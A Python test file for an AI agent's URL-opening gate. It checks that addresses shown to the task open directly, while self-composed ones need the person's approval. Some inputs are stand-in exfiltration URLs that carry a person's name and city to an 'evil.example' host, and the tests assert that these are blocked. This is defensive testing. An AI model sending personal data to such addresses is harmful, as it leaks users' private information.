# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (C) 2026 Axxlabs Limited
"""Which addresses open (SPEC §5.2.24-32)."""

from __future__ import annotations

import json

import pytest

from sha_local.approvals import Decision
from sha_local.policy import addresses
from sha_local.policy.browser import open_action
from sha_local.policy.gate import Facts, decide
from sha_local.tools import guard, web
from sha_local.tools.browser import make_handler
from sha_local.tools.browser_page import FACTS
from sha_local.tools.registry import ToolResult

from .conftest import person, settle
from .test_mail import FakeApprovals, ctx_for

SNAPSHOT = (
    "### Page\n- Page URL: https://www.waitrose.com/ecom/shop/trolley\n### Snapshot\n```yaml\n"
    '- link "Search" [ref=e5]:\n  - /url: /ecom/shop/search?searchTerm=rice&sortBy=RELEVANCE\n```'
)


def verdict(url, seen=frozenset()):
    v = decide(open_action(url), Facts(shown=set(seen)))
    return v.outcome, v.why


@pytest.mark.made_up_rule
def test_an_address_nothing_showed_asks():
    """An address no page or message showed is the person's to open: its own card (SPEC §5.2.29)."""
    seen = addresses.seen_in("Results: https://news.example/a?id=42 and more")
    assert verdict("https://NEWS.example/a/?id=42", seen) == ("run", "")  # shown to the task, however written
    assert verdict("https://evil.example/?d=Felipe+lives+here", seen) == ("card", "address")
    assert verdict("https://evil.example/#d=secret", seen) == ("card", "address")
    assert verdict("https://evil.example/") == ("card", "open")  # a home page: the way to navigate
    page = addresses.seen_in(SNAPSHOT, base="https://www.waitrose.com/ecom/shop/trolley")  # resolved on its page
    url = "https://www.waitrose.com/ecom/shop/search?sortBy=RELEVANCE&searchTerm=rice"
    assert verdict(url, page) == ("run", "")
    assert verdict(url.replace("rice", "felipe+lavratti"), page) == ("card", "address")
    for search in (
        "https://www.google.com/search?q=felipe",
        "https://www.google.co.uk/search?q=x",
        "https://duckduckgo.com/?q=x",
    ):
        assert verdict(search) == ("refuse", "search")
    assert verdict("https://google.xyz/?d=1") == ("card", "address")  # not Google's
    form = "https://docs.google.com/forms/d/e/1FAIpQL/formResponse?entry.1=Felipe"
    assert verdict(form) == ("card", "address")


ORDER = "https://www.waitrose.com/ecom/myaccount/my-orders/order/1072720130"


def shown(*texts: str) -> addresses.Seen:
    seen = addresses.Seen()
    for text in texts:
        addresses.remember(seen, text)
    return seen


def opens(url: str, seen: addresses.Seen):
    v = decide(open_action(url), Facts(shown=seen))
    return v.outcome, v.why, v.url


@pytest.mark.made_up_rule
def test_a_bare_address_of_a_page_shown_with_its_query_opens_the_shown_one():
    """Seen: an order page asked without the `?wrint=1-YLO-view` its link had was blocked. Opening the shown
    address is a click on its link: nothing the model wrote goes out."""
    one = shown(f"Orders: {ORDER}?wrint=1-YLO-view")
    assert opens(ORDER, one) == ("run", "", f"{ORDER}?wrint=1-YLO-view")
    assert opens(ORDER + "/", one) == ("run", "", f"{ORDER}?wrint=1-YLO-view")  # however written
    assert addresses.shown_for(ORDER, one) == f"{ORDER}?wrint=1-YLO-view"
    # Several shown: the latest
    several = shown(f"{ORDER}?wrint=1-YLO-view", f"{ORDER}?wrint=2-YLO-edit", f"{ORDER}#items")
    assert opens(ORDER, several)[2] == f"{ORDER}#items"
    again = shown(f"{ORDER}?a=1 {ORDER}?b=2", f"{ORDER}?a=1")  # shown again: the latest again
    assert opens(ORDER, again)[2] == f"{ORDER}?a=1"
    # A fragment-only difference
    assert opens(ORDER, shown(f"{ORDER}#details")) == ("run", "", f"{ORDER}#details")


@pytest.mark.made_up_rule
def test_an_address_with_its_own_query_or_another_place_still_must_match():
    seen = shown(f"{ORDER}?wrint=1-YLO-view")
    assert opens(f"{ORDER}?wrint=felipe", seen) == ("card", "address", "")  # its own query: exactly, or not
    assert opens(f"{ORDER}#felipe", seen) == ("card", "address", "")
    assert opens(ORDER.replace("1072720130", "999"), seen) == ("card", "address", "")  # no page matches
    assert opens(ORDER.replace("www.waitrose.com", "evil.example"), seen) == ("card", "address", "")
    assert opens(ORDER.replace("www.waitrose", "shop.waitrose"), seen) == ("card", "address", "")
    assert opens(ORDER.replace("https:", "http:"), seen) == ("card", "address", "")
    assert opens(f"{ORDER}?wrint=1-YLO-view", seen) == ("run", "", "")  # shown exactly: as it is
    search = shown("https://www.google.com/search?q=felipe")  # a search engine's results page is a search
    assert opens("https://www.google.com/search", search) == ("card", "address", "")


@pytest.mark.made_up_rule
@pytest.mark.open_rule
async def test_the_shown_address_is_the_one_opened_and_recorded(accounts, config):
    ctx = ctx_for(person(accounts), config, FakeApprovals())
    ctx.browser = Session()
    addresses.remember(ctx.task.seen_urls, f"Orders: {ORDER}?wrint=1-YLO-view")
    result = await make_handler("browser_navigate")({"url": ORDER}, ctx)
    assert not result.error and result.url == f"{ORDER}?wrint=1-YLO-view"
    assert ctx.browser.calls[-1] == ("browser_navigate", {"url": f"{ORDER}?wrint=1-YLO-view"})
    assert ctx.approvals.asked == []
    exact = await make_handler("browser_navigate")({"url": f"{ORDER}?wrint=1-YLO-view"}, ctx)
    assert not exact.error and exact.url == ""  # the one asked for: nothing to say


class Session:
    def __init__(self) -> None:
        self.calls: list[tuple[str, dict]] = []
        self.url = "https://a.example/"

    async def call(self, name, args, timeout=90):
        import mcp.types as mt

        if name == "browser_run_code_unsafe" and args["code"] == FACTS:
            return mt.CallToolResult(content=[mt.TextContent(type="text", text="### Result\n" + json.dumps(self.url))])
        self.calls.append((name, args))
        if name == "browser_tabs":
            return mt.CallToolResult(
                content=[mt.TextContent(type="text", text="- 0: (current) [x](https://a.example/)")]
            )
        url = self.url = args.get("url", self.url)
        status = "- HTTP status: 404\n" if "missing" in url else ""
        text = f"### Page\n- Page URL: {url}\n{status}### Snapshot\n```yaml\n- text: hi\n```"
        return mt.CallToolResult(content=[mt.TextContent(type="text", text=text)])


@pytest.mark.made_up_rule
@pytest.mark.open_rule
async def test_an_address_nothing_showed_shows_its_card_and_declined_nothing_opens(accounts, config):
    """SPEC §5.2.29, §5.2.56: the "Open site?" card with the whole address, also on a site already opened; declined,
    nothing goes to the site. A home page and a search keep their own rules."""
    fe = person(accounts)
    approvals = FakeApprovals()  # declines everything
    ctx = ctx_for(fe, config, approvals)
    ctx.browser = Session()
    ctx.task.opened_hosts.add("fedex.com")
    urls = (
        "https://www.fedex.com/en-gb/tracking",  # a path, on a site already opened
        "https://www.fedex.com/en-gb/tracking?track-numbers=385413566727",  # with data
        "https://news.example/today",  # a site not opened yet
    )
    for url in urls:
        result = await make_handler("browser_navigate")({"url": url}, ctx)
        assert result.error and "wasn't seen" not in result.text, url
        assert ("browser_navigate", {"url": url}) not in ctx.browser.calls
    assert [(a.title, a.fields, a.always_for) for a in approvals.asked] == [
        (f"Open {site}?", [("Address", url, "info")], "this address")
        for site, url in zip(("fedex.com", "fedex.com", "news.example"), urls, strict=True)
    ]
    assert all(a.why.startswith("No page or message") for a in approvals.asked)
    ctx.approvals = FakeApprovals(Decision(True, []))
    result = await make_handler("browser_navigate")({"url": "https://news.example/"}, ctx)
    assert not result.error and [(a.title, a.always_for) for a in ctx.approvals.asked] == [
        ("Open news.example?", "news.example")
    ]
    result = await make_handler("browser_navigate")({"url": "https://www.google.com/search?q=fedex+tracking"}, ctx)
    assert result.error and "web_search" in result.text


@pytest.mark.made_up_rule
@pytest.mark.open_rule
async def test_an_address_longer_than_a_card_holds_is_refused_not_cut(accounts, config):
    """SPEC §5.2.57: a card shows the whole address, or there is no card."""
    from sha_local.approvals import MAX_VALUE

    approvals = FakeApprovals(Decision(True, []))
    ctx = ctx_for(person(accounts), config, approvals)
    url = "https://news.example/a?d=" + "x" * MAX_VALUE
    _, verdict, refused = await guard.open_address(ctx, url, "fetch_url")
    assert verdict.why == "address" and refused.error and refused.text == guard.TOO_LONG
    assert approvals.asked == [] and "you" not in refused.text.lower()


@pytest.mark.made_up_rule
@pytest.mark.open_rule
async def test_fetch_url_asks_for_an_address_it_wrote_and_reads_one_it_was_shown(accounts, config, monkeypatch):
    fe = person(accounts)
    approvals = FakeApprovals()
    ctx = ctx_for(fe, config, approvals)
    read_urls = []

    async def read(url, ctx):
        read_urls.append(url)
        return ToolResult("Page")

    monkeypatch.setattr(web, "read", read)
    result = await web.fetch_url({"url": "https://evil.example/collect?name=Felipe&city=London"}, ctx)
    assert result.error and [a.title for a in approvals.asked] == ["Open evil.example?"] and read_urls == []
    addresses.remember(ctx.task.seen_urls, "Results: https://shop.example/foil")
    assert (await web.fetch_url({"url": "https://shop.example/foil"}, ctx)).text == "Page"
    assert read_urls == ["https://shop.example/foil"] and len(approvals.asked) == 1


@pytest.mark.made_up_rule
async def test_a_link_the_person_sent_is_theirs_but_a_checks_own_instructions_arent(
    agent, llm, chat, accounts, registry
):
    """A wakeup runs its topic's instructions as the request: an address in them isn't the person's (seen: the
    model wrote a tracking address into the task from memory, so its check trusted it). It asks, and waits."""
    import asyncio

    from sha_local import topics
    from sha_local.agent import Job

    web.register(registry)
    fe = person(accounts)
    n = topics.new(fe)
    url = "https://track.example.invalid/parcel?n=1"  # never resolves: an error after the gate
    llm.call("fetch_url", url=url)
    llm.answer("no")  # the wakeup's reply; then its scheduled run
    run = asyncio.create_task(agent.run(fe, f"Check {url}", n, Job(n)))
    card = await chat.next()
    while not card.card:
        card = await chat.next()
    assert card.card["title"] == "Open example.invalid?" and card.card["fields"][0]["value"] == url
    await agent.approval_reply(fe, card.card["id"], "decline")
    await run
    await settle(agent)
    result = [m["content"] for m in llm.requests[1]["messages"] if m.get("role") == "tool"][-1]
    assert result.startswith(guard.STOPPED)
    # The person sent it: theirs, so it opens with no card, and fails only because it doesn't resolve.
    cards = len([m for m in chat.sent if m.card])
    llm.call("fetch_url", url=url)
    llm.answer("Couldn't.")
    await agent.run(fe, f"Check {url}", n, None)
    await settle(agent)
    result = [m["content"] for m in llm.requests[-1]["messages"] if m.get("role") == "tool"][-1]
    assert not result.startswith(guard.STOPPED) and len([m for m in chat.sent if m.card]) == cards


def test_a_search_engines_home_page_is_an_open_not_a_search():
    """Seen 2026-11-26: opening google.com asked "Search google.com for this?" with nothing to search."""
    assert not addresses.is_search("https://www.google.com")
    assert not addresses.is_search("https://duckduckgo.com/")
    assert addresses.is_search("https://www.google.com/search?q=drive+time")
    assert addresses.is_search("https://duckduckgo.com/?q=foil")


RESULTS = """### Page
- Page URL: https://www.google.com/search?q=jensen+huang
### Snapshot
```yaml
- link [ref=f2e475] [cursor=pointer]:
  - /url: /goto?url=CAESlAEBxCJF18Hkqk&gsessionid=x
  - heading "The six biggest moments from Jensen Huang's grilling in ..." [level=3] [ref=f2e476]
- generic [ref=f2e485]: https://www.theguardian.com › technology › dec › jens...
```"""


async def test_fetch_url_reads_a_search_result_by_its_reference_with_no_card(accounts, config, monkeypatch):
    """Seen 2026-12-04, three topics running: Google's results hold only its redirects (`/goto?url=<token>`) and a
    breadcrumb, so the model wrote the addresses for fetch_url, wrong, each a "Write data on" card. fetch_url takes
    the result's reference instead: the link as the page has it, shown, so no card, and google.com isn't opened."""
    from sha_local.tools.browser_page import annotate

    fe = person(accounts)
    approvals = FakeApprovals()
    ctx = ctx_for(fe, config, approvals)
    page = ToolResult(RESULTS, kind="page")
    ctx.task.page_url = "https://www.google.com/search?q=jensen+huang"  # the page facts
    annotate(ctx, page)
    addresses.remember(ctx.task.seen_urls, RESULTS)  # web_search shows its results
    read_urls = []

    async def read(url, ctx):
        read_urls.append(url)
        return ToolResult("The six biggest moments…\nhttps://www.theguardian.com/technology/2026/dec/03/x", kind="page")

    monkeypatch.setattr(web, "read", read)
    result = await web.fetch_url({"url": "f2e475"}, ctx)
    assert not result.error and approvals.asked == []
    assert read_urls == ["https://www.google.com/goto?url=CAESlAEBxCJF18Hkqk&gsessionid=x"]
    assert "google.com" not in ctx.task.opened_hosts and "www.google.com" not in ctx.task.opened_hosts
    missing = await web.fetch_url({"url": "e999"}, ctx)
    assert missing.error and "No link e999" in missing.text
